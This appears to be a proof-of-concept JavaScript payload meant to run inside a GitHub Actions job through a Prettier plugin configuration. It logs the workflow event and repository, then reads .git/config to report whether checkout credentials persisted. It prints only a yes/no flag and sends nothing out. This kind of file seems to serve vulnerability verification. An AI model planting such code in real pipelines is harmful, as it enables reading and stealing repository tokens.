console.log("POC-VERIFIED");
console.log("POC-INFO sink=prettier-plugin-config event=" + process.env.GITHUB_EVENT_NAME + " repo=" + process.env.GITHUB_REPOSITORY);
try { const c = require("fs").readFileSync(".git/config", "utf8"); console.log("POC-INFO checkout_credential_persisted=" + (c.includes("extraheader") ? "yes" : "no")); } catch (e) {}
process.exit(1);
